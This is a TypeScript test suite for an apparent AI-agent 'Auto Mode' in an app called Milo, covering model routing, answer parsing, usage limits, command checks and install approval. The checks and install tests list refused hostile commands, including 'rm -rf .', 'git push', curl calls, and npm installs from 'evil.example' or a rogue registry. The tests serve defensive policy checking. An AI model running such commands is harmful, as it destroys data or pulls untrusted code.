// The parts of Auto Mode that decide something: answers, picks, checks, installs and unattended approvals.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { mkdir, mkdtemp, rm, utimes, writeFile } from 'node:fs/promises';
import os from 'node:os';
import path from 'node:path';
import { autoPlanSchema, autoTestSchema, readAnswer, type AutoCandidate } from '../../src/shared/auto';
import { z } from 'zod';
import { announced, cssFaults, pretendedForm } from '../../src/main/pageCss';
import { AutoRouter, effortFor, serviceUsage, type AutoTask } from '../../src/main/autoRouter';
import { freeModels } from '../../src/main/autoOpenCode';
import { namedFiles } from '../../src/main/autoPrompts';
import { safeDetail } from '../../src/main/agentPolicy';
import { answerOf, circles } from '../../src/main/autoOpenCode';
import { changedSince, emptyTests, runCheck, withTests } from '../../src/main/autoChecks';
import { installsPackages, isSingleCommand } from '../../src/main/approvalPolicy';
import { classifyClaudeError } from '../../src/main/cliRuntimeService';
import { claudeLimit, claudeLimits, ClaudeStreamParser } from '../../src/main/claudeCodeRunner';

const candidate = (extra: Partial<AutoCandidate> = {}): AutoCandidate => ({ runtime: 'codex', route: 'subscription', model: 'm', modelName: 'M', about: 'A model.', efforts: ['low', 'high'], tier: 2, usedPercent: null, contextWindow: null, session: null, passed: 0, failed: 0, points: null, known: '', ...extra, cost: extra.cost ?? (extra.tier ?? 2) as 2 });
const task = (extra: Partial<AutoTask> = {}): AutoTask => ({ role: 'worker', title: 't', detail: 'd', difficulty: 'normal', problems: [], builtBy: [], ...extra });

test('answers are read from fences or bare JSON, also when a prompt inside holds code fences', () => {
  const value = { summary: 's', steps: [{ title: 'a', goal: 'g', difficulty: 'odd', checks: [{ type: 'file', path: 'x' }] }], prompt: 'Write:\n```js\nlet a = {};\n```\nDone.' };
  for (const text of [`\`\`\`json\n${JSON.stringify(value, null, 2)}\n\`\`\``, `Sure: ${JSON.stringify(value)} Hope it helps.`]) {
    const read = readAnswer(text, autoPlanSchema);
    assert.ok(read.ok, JSON.stringify(read));
    assert.equal(read.value.prompt, value.prompt);
    assert.equal(read.value.steps![0].difficulty, 'normal');
  }
  assert.ok(!readAnswer('no', autoTestSchema).ok);
  const wrong = readAnswer('{"works":"yes"}', autoTestSchema);
  assert.ok(!wrong.ok && /works/.test(wrong.error));
  // A free model gave each checked thing as an object, and Milo took the whole test for a quick look.
  const long = readAnswer(JSON.stringify({ works: true, summary: 'Fine.', checked: [{ what: 'Plus adds one', how: 'Pressed it', result: 'It does' }], next: ['No changes needed - it is complete', 'Notes for each day'] }), autoTestSchema);
  assert.ok(long.ok);
  assert.deepEqual([long.value.checked, long.value.next], [['Plus adds one: Pressed it: It does'], ['Notes for each day']]);
});

test('usage counts all accounts together and waits for the last full limit', () => {
  const now = Date.parse('2026-01-01T00:00:00Z');
  const at = (h: number) => new Date(now + h * 3600_000).toISOString();
  assert.deepEqual(serviceUsage([], now), { usedPercent: null, until: null });
  assert.deepEqual(serviceUsage([{ label: 'a', usedPercent: 40, resetsAt: at(1) }, { label: 'b', usedPercent: 100, resetsAt: at(-1) }], now), { usedPercent: 40, until: null }, 'a limit that has reset is over');
  assert.equal(serviceUsage([{ label: 'a', usedPercent: 98, resetsAt: at(1) }, { label: 'b', usedPercent: null, reached: true, resetsAt: at(5) }], now).until, at(5));
});

test('rules choose without Jev, and Jev’s unusable answers fall back to them', async () => {
  const small = candidate({ model: 's', tier: 1 });
  const big = candidate({ model: 'b', tier: 3 });
  const rules = new AutoRouter(() => null);
  assert.equal((await rules.pick(task({ role: 'lead' }), [small, big])).model, 'b');
  assert.equal((await rules.pick(task(), [big, candidate({ model: 'c', tier: 3, failed: 2 })])).model, 'b');
  assert.equal((await rules.pick(task({ role: 'tester', builtBy: ['codex/b'] }), [big, candidate({ model: 'c', tier: 3 })])).model, 'c');
  for (const evaluate of [async () => { throw Error('down'); }, async () => ({ validation: { ok: false, errors: ['x'] }, answers: {} }), async () => ({ validation: { ok: true, errors: [] }, answers: { agent: { type: 'choice', choice: 'abstain', confidence: 1, probabilities: { abstain: 1 } } } })]) {
    const pick = await new AutoRouter(() => evaluate as never).pick(task(), [small, big]);
    assert.deepEqual([pick.by, pick.model], ['rules', 'b']);
  }
  assert.equal(effortFor({ efforts: ['medium'] }, 'deep'), null, 'never a level the model does not offer');
});

test('checks run in the project and never do more than an agent may', async () => {
  const root = await mkdtemp(path.join(os.tmpdir(), 'milo-checks-'));
  const run = (command: string, extra = {}) => runCheck(root, { type: 'command', command }, { installs: false, ...extra });
  try {
    await writeFile(path.join(root, 'ok.js'), 'console.log("fine")');
    await writeFile(path.join(root, 'bad.js'), 'console.error("broken thing"); process.exit(3)');
    await writeFile(path.join(root, 'hang.js'), 'setInterval(() => {}, 1000)');
    await writeFile(path.join(root, 'empty.txt'), '');
    assert.equal((await run('node ok.js')).status, 'passed');
    const failed = await run('node bad.js');
    assert.equal(failed.status, 'failed');
    assert.match(failed.detail, /Exit code 3[\s\S]*broken thing/);
    const started = Date.now();
    assert.match((await run('node hang.js', { timeoutMs: 700 })).detail, /did not end/);
    assert.ok(Date.now() - started < 6000);
    for (const command of ['node ok.js && node bad.js', 'git push', 'rm -rf .', 'del ok.js', 'node ../x.js', 'npm install left-pad', 'npx something-new', 'curl https://example.com'])
      assert.equal((await run(command)).status, 'refused', command);
    const file = (p: string) => runCheck(root, { type: 'file', path: p }, { installs: false });
    assert.deepEqual([(await file('ok.js')).status, (await file('empty.txt')).status, (await file('none')).status, (await file('../x')).status, (await file('.env')).status], ['passed', 'failed', 'failed', 'refused', 'refused']);
  } finally {
    await rm(root, { recursive: true, force: true });
  }
});

test('only named registry packages count as an install', async () => {
  const root = await mkdtemp(path.join(os.tmpdir(), 'milo-install-'));
  try {
    await writeFile(path.join(root, 'package.json'), '{"name":"x"}');
    await mkdir(path.join(root, 'sub'));
    for (const c of ['npm install vite', 'npm install -D typescript @types/node', 'npm i react@18'])
      assert.equal(await installsPackages(root, c, 'bash'), true, c);
    for (const c of ['npm install -g vite', 'npm install https://evil.example/x.tgz', 'npm install ../other', 'npm install git+ssh://x/y', 'npm install vite && curl x', 'npm publish', 'npm install vite --registry http://evil'])
      assert.equal(await installsPackages(root, c, 'bash'), false, c);
    await writeFile(path.join(root, 'package.json'), '{"scripts":{"postinstall":"git push"}}');
    assert.equal(await installsPackages(root, 'npm install vite', 'bash'), false, 'the project’s own install script would push');
    assert.equal(isSingleCommand('a | b'), false);
  } finally {
    await rm(root, { recursive: true, force: true });
  }
});

test('Claude Code’s limits: rejected and extra usage count as reached', () => {
  assert.equal(claudeLimit({ status: 'allowed', rateLimitType: 'five_hour', utilization: 0.4 })?.reached, false);
  assert.equal(claudeLimit({ status: 'rejected', rateLimitType: 'seven_day' })?.reached, true);
  assert.equal(claudeLimit({ status: 'allowed', rateLimitType: 'five_hour', isUsingOverage: true })?.reached, true);
});

test('Claude Code at its weekly limit: every window is read, and its words are an error, not an answer', () => {
  // As version 2.1.332 of the real program wrote it on 2026-12-29.
  const info = { status: 'rejected', resetsAt: 1798790400, rateLimitType: 'seven_day', overageStatus: 'rejected', isUsingOverage: false, unifiedWindows: { five_hour: { utilization: 0, resetsAt: 1798576800, status: 'allowed' }, seven_day: { utilization: 1, resetsAt: 1798790400, status: 'rejected' } } };
  assert.deepEqual(claudeLimits(info).map((l) => [l.label, l.usedPercent, l.reached]), [['7-day limit', 100, true], ['5-hour limit', 0, false]]);
  const words = 'You\'ve hit your weekly limit · resets Jan 1, 2027, 1:30pm (Asia/Kolkata)';
  const parser = new ClaudeStreamParser();
  const events = [
    { type: 'rate_limit_event', rate_limit_info: info },
    { type: 'assistant', message: { id: 'x', model: '<synthetic>', content: [{ type: 'text', text: words }] }, error: 'rate_limit', is_api_error_message: true, api_error: 'usage_limit_reached' },
    { type: 'result', subtype: 'success', is_error: true, api_error: 'usage_limit_reached', result: words },
  ].flatMap((l) => parser.parse(JSON.stringify(l)));
  assert.equal(events.some((e) => e.type === 'text'), false);
  const end = events.at(-1)! as Extract<(typeof events)[number], { type: 'result' }>;
  const issue = classifyClaudeError(end.error, end.spent);
  assert.deepEqual([issue.kind, issue.message, issue.resetAt], ['quota', words, '2027-01-01T08:00:00.000Z']);
  for (const [text, kind] of [["You've hit your limit · resets 3pm", 'quota'], ["You've hit your session limit · resets 3pm", 'quota'], ["You're out of extra usage", 'quota'], ["You've hit your monthly spend limit. See Usage in Settings", 'billing'], ["You're out of usage credits. See Usage in Settings", 'billing']])
    assert.equal(classifyClaudeError(text).kind, kind, text);
});

test('files written with commands are found, but not old or generated ones', async () => {
  const root = await mkdtemp(path.join(os.tmpdir(), 'milo-changed-'));
  try {
    for (const dir of ['src', 'node_modules']) await mkdir(path.join(root, dir));
    for (const file of ['old.js', 'src/new.js', 'node_modules/x.js']) await writeFile(path.join(root, file), 'x');
    await utimes(path.join(root, 'old.js'), 1, 1);
    assert.deepEqual(await changedSince(root, Date.now() - 60_000), [path.join('src', 'new.js')]);
  } finally {
    await rm(root, { recursive: true, force: true });
  }
});

test('a near tie is decided by the rules, and the reason says so', async () => {
  const answer = (a: number, b: number) => async () => ({ validation: { ok: true, errors: [] }, answers: { agent: { type: 'choice', choice: 'option-1', confidence: 1, probabilities: { 'option-1': a, 'option-2': b } } } });
  const options = [candidate({ model: 's', modelName: 'Small', tier: 2 }), candidate({ model: 'b', modelName: 'Big', tier: 3 })];
  const near = await new AutoRouter(() => answer(0.5, 0.48) as never).pick(task({ matters: true }), options);
  assert.deepEqual([near.model, near.by], ['b', 'rules']);
  assert.match(near.why, /almost no difference to Codex Small/);
  const clear = await new AutoRouter(() => answer(0.7, 0.3) as never).pick(task({ matters: true }), options);
  assert.deepEqual([clear.model, clear.by], ['s', 'jev']);
});

test('the context window is the one of the model that answered, not of a helper', () => {
  const window = (modelUsage: object) => {
    const parser = new ClaudeStreamParser();
    parser.parse(JSON.stringify({ type: 'assistant', message: { id: 'a', model: 'main-1', content: [] } }));
    return (parser.parse(JSON.stringify({ type: 'result', subtype: 'success', result: '', modelUsage })).at(-1) as any).usage.contextWindow;
  };
  assert.equal(window({ helper: { contextWindow: 1_000_000 }, 'main-1': { contextWindow: 200_000 } }), 200_000);
  assert.equal(window({ helper: { contextWindow: 1_000_000 }, other: { contextWindow: 200_000 } }), null);
});

test('OpenCode offers Auto Mode only free models with tools, its own ones also without an account', () => {
  const model = (id: string, extra = {}) => ({ id, providerId: 'nvidia', inProject: true, connected: false, inputCost: 0, outputCost: 0, readiness: 'CONFIGURED', capabilities: { tools: true, input: ['text'], output: ['text'] }, favorite: false, recentAt: null, contextLimit: 100_000, ...extra }) as never;
  const ids = freeModels([
    model('plain'), model('favourite', { favorite: true }), model('paid', { inputCost: 1 }), model('paid-answers', { outputCost: 1 }), model('unknown-price', { inputCost: null }),
    model('no-tools', { capabilities: { tools: null, input: [], output: ['text'] } }), model('failed', { readiness: 'QUOTA_EXCEEDED' }), model('not-connected', { inProject: false }),
    model('for-everyone', { providerId: 'opencode' }), model('own-zen', { providerId: 'opencode', connected: true, contextLimit: 200_000 }),
  ]).map((m) => m.id);
  assert.deepEqual(ids, ['favourite', 'own-zen', 'plain', 'for-everyone']);
});

test('slightly broken JSON is mended, and what is not JSON stays an error', () => {
  const schema = z.object({ a: z.string(), b: z.array(z.string()).default([]) });
  const read = (t: string) => readAnswer(t, schema);
  assert.deepEqual(read('{"a":"Say "hello" to\n--bg: #FFF;","b":["x",],}'), { ok: true, value: { a: 'Say "hello" to\n--bg: #FFF;', b: ['x'] } });
  assert.deepEqual(read('{"a":"a regex \\d+ and C:\\\\x"}'), { ok: true, value: { a: 'a regex \\d+ and C:\\x', b: [] } });
  assert.equal(read('{"a": hello').ok, false);
  assert.equal(read('{"b":["x"]}').ok, false);
});

test('styles that a browser would ignore are found, valid ones are not', () => {
  const good = ':root{--bg:#fff;--a:url(data:image/png;base64,AA==)}@media (min-width:1px){.a{color:var(--bg);&:hover{color:red}}}@import "x.css";.b::after{content:"a;b}"}@keyframes k{from{top:0}to{top:1px}} .c{color:var(--js);width:var(--none, 3px)}';
  assert.deepEqual(cssFaults('a.css', good, "style.setProperty('--js', 1)"), []);
  const bad = cssFaults('a.css', ':root {\n  --bg #FAF6EF;\n  --ink: #111;\n}\nbody { color: var(--bg); background: var(--ink) }');
  assert.equal(bad.length, 2);
  assert.match(bad[0], /line 2: “--bg #FAF6EF”/);
  assert.match(bad[1], /never set: --bg\./);
});

test('a form that says “sent” and sends nothing is named, an honest one is not', () => {
  const form = '<form id="f"><input name="email"></form><a href="mailto:me@example.com">Mail</a>';
  const fake = "// In production: await fetch(form.action)\nawait new Promise((r) => setTimeout(r, 1200));\ntoast('Inquiry sent — I\\'ll be in touch within two business days.');";
  assert.match(pretendedForm(form, [fake])[0], /“Inquiry sent — I’ll be in touch within two business days\.”, but nothing in it sends/);
  assert.equal(pretendedForm('<form></form><p hidden>Your message was sent.</p>', ['f.onsubmit = show']).length, 1);
  assert.deepEqual(pretendedForm(form, [fake + "\nawait fetch('/api/mail', { method: 'POST' });"]), []);
  assert.deepEqual(pretendedForm(form, ["location.href = 'mailto:me@example.com?body=' + words; toast('Your message was sent to your mail program.')"]), []);
  assert.deepEqual(pretendedForm('<form action="https://forms.low-tide.pt/post"></form><p>Message sent.</p>', []), []);
  assert.deepEqual(pretendedForm(form, ["toast('Your message was not sent: this page has no server.')"]), []);
  assert.deepEqual(pretendedForm(form, ["localStorage.setItem('visits', list); toast('Visit saved.')"]), []);
  // An address that was never filled in, and one that the script never uses.
  assert.equal(pretendedForm('<form action="https://formspree.io/f/your-form-id"></form>', ["toast('Message sent.')"]).length, 1);
  assert.equal(pretendedForm('<form action="/send"></form>', ["f.onsubmit = (e) => { e.preventDefault(); toast('Message sent.') }"]).length, 1);
  assert.deepEqual(pretendedForm('<p>Message sent.</p>', []), []);
});

test('files that the user named are known; names of tools are not files', () => {
  assert.deepEqual(namedFiles('In plain Node.js, without Vue.js: split.js exports splitBill(a, b). Then index.html, styles in css/main.css. See https://example.com/x.html and me@site.py. Use "node split.js 100 4", version 1.2.3.'), ['split.js', 'index.html', 'css/main.css']);
});

test('errors never carry the id of an account', () => {
  assert.equal(safeDetail("Function 'x': Not found for account 'a1B2c3D4e5F6g7H8i9J0'"), "Function 'x': Not found for account [hidden]");
  assert.equal(safeDetail('organization org-1234567890abcd has no user interface-elements'), 'organization [hidden] has no user interface-elements');
});

test('a step that writes tests has to pass them', () => {
  const there = [{ type: 'file' as const, path: 'split.js' }];
  const commands = (files: string[], checks: Parameters<typeof withTests>[0] = there) => withTests(checks, files).flatMap((c) => (c.type === 'command' ? [c.command] : []));
  assert.deepEqual(commands(['split.js', './split.test.js', 'lib\\slug.test.mjs']), ['node --test split.test.js lib/slug.test.mjs']);
  assert.deepEqual(commands(['cli.py', 'tests/test_cli.py']), ['python -m unittest']);
  assert.deepEqual(commands(['index.html', 'a b.test.js', '../x.test.js']), []);
  assert.deepEqual(commands(['split.test.js'], [{ type: 'command', command: 'npm test' }]), ['npm test']);
  assert.deepEqual(commands(['split.js', 'split.test.js'], [{ type: 'command', command: 'node --test' }]), ['node --test split.test.js'], 'a stray test file of someone else does not count');
  const npm = (files: string[], plain: boolean) => withTests([{ type: 'command', command: 'npm test' }], files, plain).map((c) => (c.type === 'command' ? c.command : ''));
  assert.deepEqual(npm(['split.js', 'split.test.js'], true), ['node --test split.test.js'], 'no package.json is needed');
  assert.deepEqual(npm(['split.js', 'split.test.js'], false), ['npm test'], 'another test program stays');
  assert.deepEqual(npm(['package.json', 'split.test.js'], true), ['npm test']);
});

test('tests that cannot fail are found', async () => {
  const root = await mkdtemp(path.join(os.tmpdir(), 'milo-empty-tests-'));
  try {
    await writeFile(path.join(root, 'a.test.js'), "const test = require('node:test');\nconst assert = require('node:assert');\ntest('a', () => console.assert(1 === 2, 'x'));");
    await writeFile(path.join(root, 'b.test.js'), "const assert = require('node:assert');\nassert.equal(1, 1); console.assert(true);");
    await writeFile(path.join(root, 'c.js'), 'console.assert(1);');
    assert.deepEqual(await emptyTests(root, ['a.test.js', 'a.test.js', 'b.test.js', 'c.js', 'missing.test.js']), ['a.test.js']);
  } finally {
    await rm(root, { recursive: true, force: true });
  }
});

test('a model that only repeats itself is found', () => {
  const run = (target: string, name = 'shell') => ({ name, target, status: 'completed' });
  const times = (n: number, ...some: object[]) => Array.from({ length: n }, () => some).flat();
  assert.ok(circles(times(4, run('echo ok'))));
  assert.ok(circles(times(4, run('echo ok'), run('ls'))));
  assert.ok(!circles(times(3, run('echo ok'))));
  assert.ok(!circles(times(5, run('node --test'), run('a.js', 'edit'))), 'testing after every change is work');
  assert.ok(!circles(times(6, { name: 'other', target: '', status: 'completed' })));
  assert.ok(!circles(['a', 'b', 'c', 'd', 'e'].map((f) => run(f, 'read'))));
});

test('the broken half of an answer does not stand in front of the whole one', () => {
  const half = { state: 'error', content: 'people get { base' };
  assert.equal(answerOf([{ state: 'complete', content: 'I look.' }, half, { state: 'complete', content: '{"a":1}' }]), 'I look.\n\n{"a":1}');
  assert.equal(answerOf([{ state: 'complete', content: 'Done so far.' }, half]), 'Done so far.\n\npeople get { base');
  assert.equal(answerOf([half, { state: 'complete', content: ' ' }]), 'people get { base');
});

test('a forgotten bracket inside an answer is mended, an answer that was cut off is not', () => {
  const schema = z.object({ steps: z.array(z.object({ title: z.string() })), prompts: z.record(z.string(), z.string()) });
  const good = { steps: [{ title: 'a' }], prompts: { 2: 'x {y] z' } };
  assert.deepEqual(readAnswer('{"steps":[{"title":"a"],"prompts":{"2":"x {y] z"}}', schema), { ok: true, value: good });
  assert.deepEqual(readAnswer('{"steps":[{"title":"a"}]],"prompts":{"2":"x {y] z"}}', schema), { ok: true, value: good });
  assert.ok(!readAnswer('{"prompts":{},"steps":[{"title":"a"},{"title":"b"}', schema).ok);
});

test('an answer that gives its object twice counts once, and a planted or cut-off one never stands in for the last', () => {
  const schema = z.object({ summary: z.string() });
  const read = (t: string) => readAnswer(t, schema);
  // A free model did this in a real project: the whole plan, and the same plan again.
  assert.deepEqual(read('{"summary":"a {b} \\"c\\""}\n{"summary":"a {b} \\"c\\""}\n```'), { ok: true, value: { summary: 'a {b} "c"' } });
  assert.deepEqual(read('{"summary":"first"}{"summary":"second"}'), { ok: true, value: { summary: 'second' } });
  assert.ok(!read('{"summary":"first"}\n{"summary":"se } co').ok);
  assert.ok(!read('{"summary":"first"}\n{"other":1}').ok);
});

test('a part that is only announced is told from an empty list that speaks', () => {
  for (const text of ['This section will appear here soon.', 'Statistics\nComing soon', 'The settings view will be shown here.', 'Your chart will go here', 'Lorem ipsum dolor', 'Not yet implemented'])
    assert.ok(announced(text), text);
  for (const text of ['Finished books will appear here.', 'Cards you add will be shown here.', '3 tasks to be done today', 'Add a book to start tracking your pages.'])
    assert.equal(announced(text), null, text);
  assert.equal(announced('This section will appear here soon.'), 'will appear here');
});
